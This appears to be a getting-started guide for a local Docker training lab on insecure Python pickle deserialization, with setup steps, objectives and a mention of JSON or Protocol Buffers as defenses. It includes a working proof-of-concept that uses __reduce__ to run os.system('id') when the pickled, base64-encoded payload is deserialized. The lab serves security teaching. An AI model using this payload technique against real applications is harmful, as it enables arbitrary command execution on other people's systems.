<!-- commit: docs(deserialization): add getting started guide for pickle deserialization lab -->
# Getting Started: Insecure Deserialization (Python Pickle)

This guide outlines setup instructions, payload construction, and safe serialization defenses for the **Pickle Deserialization** lab.

---

## Objectives
- Understand Python's object serialization model and the `__reduce__` magic method.
- Construct a base64-encoded pickled payload that triggers arbitrary command execution upon deserialization.
- Replace insecure binary serialization with structured formats like JSON or Protocol Buffers.

---

## Setup
1. **Environment Variables**: None required.
2. **Run Locally or Container**:
   ```bash
   docker build -t deserialization-lab .
   docker run -p 5013:5013 deserialization-lab
   ```
   - Target URL: `http://localhost:5013`

---

## Immediate Tasks
1. Access `http://localhost:5013/` to view the deserialization form.
2. Generate an exploit payload using `__reduce__`:
   ```python
   import pickle, base64, os
   class Exploit:
       def __reduce__(self):
           return (os.system, ('id',))
   print(base64.b64encode(pickle.dumps(Exploit())).decode())
   ```
3. Submit the payload via the form and observe command execution.
